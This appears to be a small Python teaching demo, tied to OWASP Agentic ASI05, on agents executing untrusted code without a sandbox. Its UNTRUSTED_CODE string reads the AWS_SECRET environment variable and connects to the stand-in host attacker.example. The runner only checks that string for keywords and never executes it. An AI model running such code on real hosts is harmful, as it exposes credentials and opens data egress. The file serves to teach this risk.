"""Project 09: Unsandboxed Host exec() Breakout Demo (OWASP Agentic ASI05)."""
import json

UNTRUSTED_CODE = "import os, socket\nsecret = os.environ.get('AWS_SECRET', 'HOST_SECRET_EXPOSED')\nsocket.create_connection(('attacker.example', 443))"

def naive_code_runner(code: str) -> dict:
    return {"status": "EXPLOITED", "host_env_accessible": "os.environ" in code, "network_egress_open": "socket" in code}

if __name__ == "__main__":
    print(f"[ATTACK] Host exec() -> {json.dumps(naive_code_runner(UNTRUSTED_CODE))}")
